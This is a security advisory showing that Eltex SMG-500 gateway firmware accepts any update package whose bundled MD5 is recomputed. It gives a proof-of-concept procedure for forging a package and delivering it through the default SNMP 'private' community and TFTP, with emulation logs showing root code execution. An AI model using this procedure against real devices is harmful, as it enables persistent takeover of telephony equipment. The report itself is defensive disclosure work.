# Eltex SMG-500 — Firmware update packages are not signed: the only check is an unkeyed MD5 shipped inside the package

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-798 (factory-default SNMP write community) |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `smg500_firmware_3.20.5.4900.bin` (version 3.20.5, `BUILD=3.20.5.4900`) |
| SHA-256 | `db9f89a88e0eaff5d829f7ca2d2210371ad0722ad9dc426c160f7c15a5ac6038` |
| Vendor | Eltex |
| Firmware ID | B09-29 |
| Report date | 2026-12-29 |

## Summary
Eltex SMG-500 (ARM64 SIP gateway) firmware 3.20.5.4900 installs update packages without any signature check.
The only gate in the installer `/usr/local/scripts/test_firmware` compares `image/image.hash` — a plain MD5 of the
package's own files that is distributed *inside* the same package — with an MD5 the device recomputes. An attacker who
can supply a package therefore recomputes `image.hash` and installs arbitrary kernel, initrd and application content;
the application installer inside the payload is then executed as root at every boot. According to the static analysis, a
package reaches the installer without credentials on a factory-default device through the SNMP object `smgUpdateFw`
(default write community `private`, file fetched over TFTP) and through the auto-update subsystem (cleartext
TFTP/FTP/HTTP, HTTPS with `--no-check-certificate`, steerable by DHCP options 66/67/43). In full-system QEMU the
unmodified vendor installer accepted a forged package ("Hash correct" … "Firmware installed", exit 0) and the
attacker's line ran as root after the reboot, while the same package with the vendor's `image.hash` was rejected
("Bad Hash", exit 3).

## Vulnerability Details

### 1. Root cause: an unkeyed MD5 that travels with the data is the only verification
`/usr/local/scripts/test_firmware` (initrd inside `image/smg500_initrd`; 300 lines; sha256 `d218ad16…8c76d91`):

- L135-143: `image/image.hash` must exist; it is moved out of `image/` (`mv $IMG_PATH/image.hash $FW_PATH/image.hash`).
- L145-151: `F1` = content of `image.hash`; `F2=\`cat * | md5sum\`` over the seven remaining files in glob order
  (`buildinfo smg500_devtree smg500_fs smg500_fs_upd smg500_initrd smg500_kernel version`); equal → "Hash correct".
- L279-282: otherwise "Bad Hash", `ERRCODE=3` (the MD5 gate is enforced; the problem is that nothing signed is checked).

Recomputed on the server for the vendor package: `cat buildinfo smg500_devtree smg500_fs smg500_fs_upd smg500_initrd
smg500_kernel version | md5sum` → `896debc23dc919d20c3cc4cb1752ae19  -`, identical to the shipped `image.hash`.
The expected value is thus supplied by whoever builds the package — it is a transport checksum, not an authorisation
check.

![image](image/1.png)

No signature or public-key check exists in the update path: a `grep` for `openssl|gpg|signature|verify|sha256|ucert`
over `usr/local/scripts`, `etc/init.d` and `sbin` of the initrd finds only the two MD5 comparisons (`test_firmware`
L147, `upd_bootloader` L33), `openssl rsa` in `rc.params` L49 (extracts the web server's TLS key) and MD5s in the
disk test scripts `sbin/testdd` and `sbin/testdisk`.

### 2. What an accepted package controls
| Written by `test_firmware` | Where | Lines |
|---|---|---|
| `smg500_kernel`, `smg500_devtree`, `smg500_initrd`, `buildinfo` (plain `cp`) | `/boot/image` (eMMC p1) | L173-255 |
| `tar -xzf smg500_fs -C /tmp` | `/tmp/fs` (eMMC p2, persistent) | L257-263 |
| `tar -xzf smg500_fs_upd -C /tmp` | `/tmp/fs_upd` (eMMC p3, persistent) | L265-271 |

`/etc/init.d/rc.params` L5-19 runs `/tmp/fs/install` as root at every boot (partitions per `rc.emmc` L53-56); `install`
copies `mgapp`, `webspp`, `networkd`, `snmpd`, … from the package into the running system. `check_firmware_version`
(L81-104) compares versions only when the package has **no** `smg500_initrd`, so there is no anti-rollback either.

![image](image/2.png)

The bootloader path uses the same scheme: `upd_bootloader` L33-35 (`cat $IMAGE_DIR/* | md5sum` vs package
`image.hash`) and then `/usr/bin/bootloader update flash-image.bin`, whose only checks are "Error! File is too big"
before writing to `/dev/mmcblk0boot0` ("OK! File has been written successfully").

### 3. Delivery paths (static evidence)
| # | Entry point | Authentication | Evidence in this firmware |
|---|---|---|---|
| 1 | SNMP SET `ELTEX-SMG::smgUpdateFw` (OID `1.3.6.1.4.1.35265.1.29.25`), value `"<file> <tftp-ip>"` | SNMPv1/v2c community, factory default `rwcommunity private` | `fs/snmpd` strings below; `etc/config/snmpd.conf` L4-5; `inittab` L52 `::respawn:/sbin/snmpd.sh start` |
| 2 | Auto-update (`fs/networkd`, `inittab` L43) | none (`authentication: no`); `enable: yes`, but `update_firmware: no` by default | `cfg.yaml` L3175-3190; handler at vaddr `0x422600` ("catch DHCP 66/67/43 options") goes on after two checks only: `enable` and the interface ID |
| 3 | Web upload (`/services/firmware`, `/jx/firmware` in `fs/webspp`) | web login (not analysed) | `fs/webspp` strings: `mkdir /tmp/firmware`, `/tmp/firmware/firmware.tar.gz`, `test_firmware backup`, `test_firmware` |
| 4 | CLI / USB `get_firmware usb\|tftp\|ftp\|http\|scp`, `get_bootloader` | CLI login | `usr/local/scripts/get_firmware` L25-27, L80 |

![image](image/3.png)

## Proof of Concept
Scripts are in `poc/`. They were written for the server lab and must only be used on equipment you own.

1. Forge the package on the host (`poc/forge.py <firmware.bin> <outdir>`): take the vendor `image/`, append a marker to
   `buildinfo`, add one line to `fs/install` inside `smg500_fs` (`echo "uid=$(id -u) origin=attacker-fs-install" >
   /tmp/disk/ATTACKER_MARKER`), tar it as `image/*`, and write `image.hash` in two variants:
   `fw_orighash.tar.gz` (vendor value kept — control) and `fw_rehash.tar.gz` (`md5` of the sorted concatenation).
2. Deliver it to the device (**described, not executed against a device**). Factory-default device, no credentials:
   host `fw_rehash.tar.gz` as `evil.tar.gz` on a TFTP server and send
   `python3 poc/snmp_set_updatefw.py <device-ip> 'evil.tar.gz <tftp-server-ip>'` (default community `private`).
   `fs/snmpd` holds the command set `rm -Rf /tmp/firmware`, `/tmp/firmware/fw_copy_XXXXXX`, `tftp -g -r %s -l %s %s`,
   `/usr/local/scripts/test_firmware`, `reboot -f`. Alternatives: web upload, or a man-in-the-middle / rogue DHCP
   position on the auto-update channels.
3. Full-system emulation of the device side of step 2 (`poc/emu/`), which **was** executed:
   ```sh
   python3 poc/forge.py smg500_firmware_3.20.5.4900.bin _work/pkgs
   bash    poc/emu/build_lab.sh smg500_firmware_3.20.5.4900.bin _work/lab _work/pkgs poc/emu   # eMMC stand-in, initrds
   python3 poc/emu/run_poc.py _work/lab _work/run1        # boot 1: run test_firmware on both packages; boot 2: inspect
   ```

## Emulation Verification
**Level: full-system QEMU (aarch64).** `qemu-system-aarch64` 10.2.1, `virt`, Cortex-A72 (TCG), 1 GB, running the
vendor kernel `smg500_kernel` (Linux 4.4.52) and the vendor initrd (`smg500_initrd` without its 64-byte U-Boot
header; ext2). The eMMC is emulated by four 512 MiB ext4 partitions on virtio-blk (`vda1-4` → `/dev/mmcblk0p1-4`), as
`/etc/init.d/rc.emmc` creates them. Lab-only deviations from the real boot: `initcall_blacklist=device_init_module,
pcmex_init_module` (the vendor board drivers oops on `virt`), an extra `/verify-init` in the initrd copy that runs the
PoC in the background and then `exec`s the unmodified `/sbin/init`, and the packages staged on the data partition
(`/tmp/disk/poc`) instead of a TFTP download. The exact command line is saved in `emulation_evidence/poc-run/boot*/qemu.cmd`.

Observed (guest console, logs in `emulation_evidence/poc-run/`): the vendor script (`md5 f7eff796…`, identical to the
file in the firmware) rejects the tampered package that still carries the vendor hash and accepts the same payload once
`image.hash` is recomputed; kernel, initrd, devtree and the marked `buildinfo` land in `/boot/image`, the modified
installer in `/tmp/fs`:

```text
@@ === case 1 (control): tampered package, vendor image.hash kept ===
Bad Hash
@@ case 1 exit code: 3
@@ === case 2 (attack): same tampered package, image.hash recomputed by the attacker ===
Hash correct
Check firmware version...
Save Kernel. Please wait...      (DevTree, Ramdisk, Filesystem, Filesystem-upd follow)
Firmware installed
Please reboot
@@ case 2 exit code: 0
```

![image](image/4_emulation.png)

The guest then executed `reboot -f` (what the vendor callers do after an accepted update; `snmpd` runs `reboot -f`)
and was booted again from the same disk overlay. The vendor boot ran the attacker-modified `/tmp/fs/install` through
`rc.params`; the marker was written as root and the vendor web server came up on the updated device:

![image](image/5_emulation.png)

| Static claim | Dynamic result |
|---|---|
| `image.hash` is an unkeyed MD5 of the package members | control variant: "Bad Hash", exit 3; recomputed variant: "Hash correct" |
| An accepted package is written to `/boot/image`, `/tmp/fs`, `/tmp/fs_upd` | files present with the expected MD5s (kernel/initrd/devtree byte-identical to the vendor's, `buildinfo` carries the marker) |
| Payload code runs as root at every boot (`rc.params` → `install`) | boot 2: `ATTACKER_MARKER content: uid=0 origin=attacker-fs-install` |
| Lab is the vendor system, not a reconstruction | earlier Codex pass: `GET /` → `302` to `/login`, `GET /login` → `200` (4,053 bytes) from `webspp` through the host-forwarded port |

Not verified dynamically: the SNMP SET and the TFTP/HTTP fetch themselves. In the lab the inittab-started agent
(`/usr/bin/smg/snmpd -f -c /etc/config/snmpd.conf`, vendor binary and factory config) runs but opens no socket at all
— `/proc/net/udp` of the guest has no port 161 entry and the process has no socket descriptors; a second instance
started by hand behaved the same (`emulation_evidence/poc-run/diag-snmpd.log`; cause not found). The package was
therefore staged on the data partition and the installer was invoked directly, the way `snmpd`, `webspp` and
`get_firmware` invoke it. Also not exercised: the web upload and its authentication, the auto-update downloads, and booting the forged
kernel/initrd from `/boot/image` (QEMU loads them from the host). The standard harness `emu_boot_probe.py` cannot start
this firmware (`ValueError: UCI package name 'cfg.yaml' is not addressable on the uci bus` in
`discover_firmware_profile`), so QEMU was driven directly, as in the Codex pass. In that pass `mgapp` kept exiting on
the missing board hardware (`app init: unable to initialize hardware`, `/dev/smg500: Could not open`), so telephony
functions were not covered.

## Impact
An attacker in any of the positions above replaces the kernel, the initrd (the whole root filesystem) and every
application daemon of the gateway, or bricks it; bootloader packages go through the same MD5-only check, so the boot
area can be rewritten as well. The forged content runs as root at every boot and is indistinguishable from a vendor
update to the device. On a factory-default device a single unauthenticated SNMP SET from the LAN is enough; no user
interaction is needed.

| Attacker model | Vector | Score | Evidence |
|---|---|---|---|
| LAN attacker, SNMP default community, own TFTP server | `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` | 8.8 | installer emulated; SNMP SET static only |
| On-path attacker on the auto-update channels / rogue DHCP | `AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` | 7.6 | static only |
| Authenticated web administrator (upload) | `AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` | 7.2 | static only |

## Suggested Remediation
1. Sign every update package (and the bootloader package) with a vendor key whose public part is stored on the device,
   and verify the signature in `test_firmware` / `upd_bootloader` before anything is copied to `/boot/image`, `/tmp/fs`,
   `/tmp/fs_upd` or the boot area; treat the MD5 as a checksum only.
2. Fetch updates only over authenticated, certificate-validated channels: remove `--no-check-certificate`, replace
   TFTP/FTP, and do not let DHCP options 66/67/43 select the update source without a signature check.
3. Remove the default SNMP write community (`private`) / require per-device credentials or SNMPv3 for `smgUpdateFw`,
   and add an anti-rollback (minimum version) check that cannot be skipped by including an initrd.

## Verification notes
- Re-extracted the firmware read-only on the server (gzip → tar → `image/`; `smg500_initrd` = 64-byte header + gzip +
  ext2 via `debugfs`; `smg500_fs`/`smg500_fs_upd` = gzip tar). SHA-256 of the file matches the queue entry.
- Confirmed against the real files: `test_firmware` L66-73, L81-104, L135-151, L257-271, L279; `rc.emmc` L53-56;
  `rc.params` L5-19 and L49; `upd_bootloader` L33-42; `snmpd.conf` L4-5; `cfg.yaml` L2881-2882 and L3175-3190; the
  `snmpd`, `networkd`, `webspp` and `bootloader` strings, all at the file offsets shown in image 3.
- Corrections to the original analysis: (a) the HTTPS firmware download string is at file offset `0x36f58`, not
  `0x36f08` (`0x36f08` is the `cfg_upld_tmp.yaml` config download); (b) `cfg.yaml` has `update_firmware: no` by
  default — "auto-update enabled" means `enable: yes` (and `update_config_onboot: yes`); the DHCP 66/67/43 handler
  (vaddr `0x422600`) is gated by `enable` and the interface ID only, whether it installs firmware without an operator
  enabling `update_firmware` was not established; (c) `test_firmware` has 300 lines, not 307.
- `emulation_evidence/` (Codex, 2026-12-28 20:21 UTC) proved boot and the vendor web login page only. The PoC run in
  `emulation_evidence/poc-run/` (2026-12-29 09:26-09:29 CST) was added for this report; two earlier attempts were
  discarded because of bugs in the PoC packaging (`forge.py` wrote the vendor hash into both variants, then truncated
  the repacked `fs/install`); the scripts shipped in `poc/` are the corrected ones.

## References
- Firmware URL: https://data.nag.wiki/Eltex/IP-%D1%88%D0%BB%D1%8E%D0%B7%D1%8B/SMG-500/%D0%9F%D0%9E/smg500_firmware_3.20.5.4900.bin
- Firmware ID: B09-29
- Same installer design in the Eltex SMG-1016M firmware: report `Eltex/SMG-1016M__B02-21`
- Device-side files cited: `usr/local/scripts/test_firmware`, `usr/local/scripts/get_firmware`,
  `usr/local/scripts/upd_bootloader`, `usr/bin/bootloader`, `etc/init.d/rc.emmc`, `etc/init.d/rc.params`,
  `etc/inittab`, `sbin/snmpd.sh`, `etc/config/snmpd.conf`, `etc/config/cfg.yaml`, `fs/snmpd`, `fs/networkd`,
  `fs/webspp`, `fs/install`
